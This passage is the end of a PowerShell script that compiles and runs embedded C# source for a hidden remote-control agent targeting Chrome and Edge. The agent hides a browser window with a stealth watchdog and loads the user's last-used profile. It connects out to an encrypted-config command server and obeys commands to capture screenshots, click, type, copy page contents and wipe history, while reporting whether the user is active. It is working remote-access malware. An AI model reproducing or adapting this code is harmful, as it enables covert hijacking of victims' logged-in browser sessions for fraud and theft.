                tb.DeleteTab(hwnd);
            }
            catch { }
        }

        private void StartStealthWatchdog(IntPtr targetHwnd)
        {
            new Thread(() =>
            {
                while (_chromeTopHwnd == targetHwnd && IsWindow(targetHwnd))
                {
                    ApplyStealthStyle(targetHwnd);
                    Thread.Sleep(250);
                }
            }) { IsBackground = true }.Start();
        }

        private IntPtr FindDeepRenderWidget()
        {
            IntPtr found = IntPtr.Zero;
            EnumChildWindows(_chromeTopHwnd, (hWnd, lParam) => { StringBuilder sb = new StringBuilder(256); GetClassName(hWnd, sb, sb.Capacity); if (sb.ToString() == "Chrome_RenderWidgetHostHWND") { found = hWnd; return false; } return true; }, IntPtr.Zero);
            return found;
        }

        private List<IntPtr> GetDesktopBrowserWindows(string targetProcName)
        {
            var list = new List<IntPtr>();
            EnumWindows((hWnd, lParam) =>
            {
                if (!IsWindowVisible(hWnd)) return true;
                StringBuilder sb = new StringBuilder(256);
                GetClassName(hWnd, sb, sb.Capacity);
                if (sb.ToString() == "Chrome_WidgetWin_1" && GetWindowTextLength(hWnd) > 0)
                {
                    uint pid = default(uint);
                    GetWindowThreadProcessId(hWnd, out pid);
                    try { if (Process.GetProcessById((int)pid).ProcessName.Equals(targetProcName, StringComparison.OrdinalIgnoreCase)) list.Add(hWnd); } catch { }
                }
                return true;
            }, IntPtr.Zero);
            return list;
        }

        private string FindBrowserExecutable(bool isEdge)
        {
            string exeName = isEdge ? "msedge.exe" : "chrome.exe";
            string subPath = isEdge ? @"Microsoft\Edge\Application\msedge.exe" : @"Google\Chrome\Application\chrome.exe";
            string[] regs = { @"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\" + exeName, @"HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\" + exeName };
            foreach (var r in regs) { string v = Registry.GetValue(r, "", null) as string; if (!string.IsNullOrEmpty(v) && File.Exists(v)) return v; }
            string[] fb = { Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), subPath), Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86), subPath), Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), subPath) };
            return fb.FirstOrDefault(File.Exists);
        }

        private string GetLastUsedProfileName(bool isEdge, out string fullProfilePath)
        {
            string ud = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), isEdge ? @"Microsoft\Edge\User Data" : @"Google\Chrome\User Data");
            string ls = Path.Combine(ud, "Local State");
            string sel = "Default";
            if (File.Exists(ls))
            {
                try
                {
                    var root = new JavaScriptSerializer { MaxJsonLength = int.MaxValue }.Deserialize<Dictionary<string, object>>(File.ReadAllText(ls, Encoding.UTF8));
                    var p = root["profile"] as Dictionary<string, object>;
                    if (p != null && p.ContainsKey("last_used") && Directory.Exists(Path.Combine(ud, p["last_used"] as string ?? ""))) sel = p["last_used"] as string;
                }
                catch { }
            }
            fullProfilePath = Path.Combine(ud, sel);
            return sel;
        }

        public void Dispose() { if (_conflictGuard != null) _conflictGuard.Dispose(); StopAndDeleteHistory(); }
    }
}


namespace DesktopChromeAgent
{
    internal static class Program
    {
        [DllImport("user32.dll")] private static extern bool SetProcessDPIAware();
        private static string ServerIp = "127.0.0.1";
        private static int ServerPort = 9000;

        [STAThread]
        static void Main(string[] args)
        {
            try { SetProcessDPIAware(); } catch { }
            LoadServerConfig();

            bool createdNew = default(bool);
            using (Mutex mutex = new Mutex(true, "Global\\DesktopChromeAgent_SingleInstance", out createdNew))
            {
                if (!createdNew) return;
                Thread workerThread = new Thread(RunAgentLoop) { IsBackground = false };
                workerThread.Start();
                workerThread.Join();
            }
        }

        private static void LoadServerConfig()
        {
            string localCfg = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "agent_config.dat");
            string appDataCfg = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "DesktopChromeAgent", "agent_config.dat");
            string target = File.Exists(localCfg) ? localCfg : (File.Exists(appDataCfg) ? appDataCfg : null);
            if (target == null) return;

            try
            {
                string[] parts = PacketCrypto.DecryptConfigFromFile(target).Trim().Split(':');
                if (parts.Length >= 1 && !string.IsNullOrWhiteSpace(parts[0])) ServerIp = parts[0].Trim();
                int port = default(int);
                if (parts.Length >= 2 && int.TryParse(parts[1].Trim(), out port)) ServerPort = port;
            }
            catch { }
        }

        private static void RunAgentLoop()
        {
            bool userAlertPending = false;
            using (var engine = new VirtualChromeEngine())
            {
                string alertBrowser = "CHROME"; engine.OnUserBrowserAlert += (bType) => { alertBrowser = bType; userAlertPending = true; };
                while (true)
                {
                    try
                    {
                        using (TcpClient client = new TcpClient())
                        {
                            client.Connect(ServerIp, ServerPort);
                            using (NetworkStream ns = client.GetStream())
                            {
                                PacketCrypto.SendEncryptedString(ns, string.Format("HELLO|READY|{0}", Environment.MachineName));
                                while (true)
                                {
                                    byte[] raw = PacketCrypto.ReceiveDecrypted(ns);
                                    if (raw == null) break;
                                    string[] parts = Encoding.UTF8.GetString(raw).Split('|');
                                    string cmd = parts[0].ToUpperInvariant();

                                    switch (cmd)
                                    {
                                        case "PING":
                                            string alertTag = userAlertPending ? string.Format("|USER_ALERT_{0}", alertBrowser) : ""; userAlertPending = false; string stateStr = engine.IsUserUsingBrowser ? "PONG|USER_BUSY" : (engine.IsActive ? "PONG|CHROME_ACTIVE" : "PONG|CHROME_IDLE"); PacketCrypto.SendEncryptedString(ns, stateStr + alertTag);
                                            break;
                                        case "LAUNCH":
                                            string url = parts.Length > 1 ? parts[1] : "https://google.com"; string bType = parts.Length > 2 ? parts[2] : "CHROME"; bool ok = engine.LaunchInVirtualDesktop(url, bType);
                                            PacketCrypto.SendEncryptedString(ns, ok ? "OK|LAUNCHED" : "ERR|USER_CHROME_RUNNING_OR_FAILED");
                                            break;
                                        case "CAPTURE":
                                            byte[] jpg = engine.CaptureJpeg(75L);
                                            if (jpg != null && jpg.Length > 0)
                                            {
                                                byte[] buf = new byte[4 + jpg.Length];
                                                Encoding.ASCII.GetBytes("IMG|").CopyTo(buf, 0);
                                                jpg.CopyTo(buf, 4);
                                                PacketCrypto.SendEncrypted(ns, buf);
                                            }
                                            else PacketCrypto.SendEncryptedString(ns, "ERR|NOT_ACTIVE");
                                            break;
                                        case "CLICK":
                                            int x = default(int); int y = default(int);
                                            if (parts.Length >= 3 && int.TryParse(parts[1], out x) && int.TryParse(parts[2], out y))
                                            { engine.SendClick(x, y); PacketCrypto.SendEncryptedString(ns, "OK|CLICK"); }
                                            break;
                                        case "DRAG":
                                            int x1 = default(int); int y1 = default(int); int x2 = default(int); int y2 = default(int);
                                            if (parts.Length >= 5 && int.TryParse(parts[1], out x1) && int.TryParse(parts[2], out y1) && int.TryParse(parts[3], out x2) && int.TryParse(parts[4], out y2))
                                            { engine.SendDrag(x1, y1, x2, y2); PacketCrypto.SendEncryptedString(ns, "OK|DRAG"); }
                                            break;
                                        case "WHEEL":
                                            int d = default(int);
                                            if (parts.Length >= 2 && int.TryParse(parts[1], out d))
                                            { engine.SendWheel(d, 640, 400); PacketCrypto.SendEncryptedString(ns, "OK|WHEEL"); }
                                            break;
                                        case "TEXT":
                                            if (parts.Length >= 2) { engine.SendText(parts[1]); PacketCrypto.SendEncryptedString(ns, "OK|TEXT"); }
                                            break;
                                        case "PASTE":
                                            if (parts.Length >= 2) { engine.SendPasteText(parts[1]); PacketCrypto.SendEncryptedString(ns, "OK|PASTE"); }
                                            break;
                                        case "KEY":
                                            int vk = default(int);
                                            if (parts.Length >= 2 && int.TryParse(parts[1], out vk)) { engine.SendKey(vk); PacketCrypto.SendEncryptedString(ns, "OK|KEY"); }
                                            break;
                                        case "COPY":
                                            PacketCrypto.SendEncryptedString(ns, "CLIP|{Convert.ToBase64String(Encoding.UTF8.GetBytes(engine.CopySelectedText() ?? ""))}");
                                            break;
                                        case "COPYALL":
                                            PacketCrypto.SendEncryptedString(ns, "CLIPALL|{Convert.ToBase64String(Encoding.UTF8.GetBytes(engine.GetPageHtml() ?? ""))}");
                                            break;
                                        case "CLOSE":
                                            engine.StopAndDeleteHistory();
                                            PacketCrypto.SendEncryptedString(ns, "OK|CLOSED_AND_CLEANED");
                                            break;
                                        case "DISCONNECT":
                                        case "EXIT":
                                            PacketCrypto.SendEncryptedString(ns, "OK|AGENT_TERMINATED");
                                            engine.StopAndDeleteHistory();
                                            try { client.Close(); } catch { }
                                            Environment.Exit(0);
                                            break;
                                    }
                                }
                            }
                        }
                    }
                    catch { Thread.Sleep(4000); }
                }
            }
        }
    }
}
'@

$refs = @(
    "System.dll",
    "System.Core.dll",
    "System.Drawing.dll",
    "System.Management.dll",
    "System.Web.Extensions.dll",
    "System.Windows.Forms.dll",
    "UIAutomationClient",
    "UIAutomationTypes",
    "WindowsBase"
)

Add-Type -TypeDefinition $sourceCode -ReferencedAssemblies $refs -Language CSharp
$entry = [DesktopChromeAgent.Program].GetMethod("Main", [System.Reflection.BindingFlags]"Static,NonPublic,Public")
$entry.Invoke($null, @(,[string[]]@()))
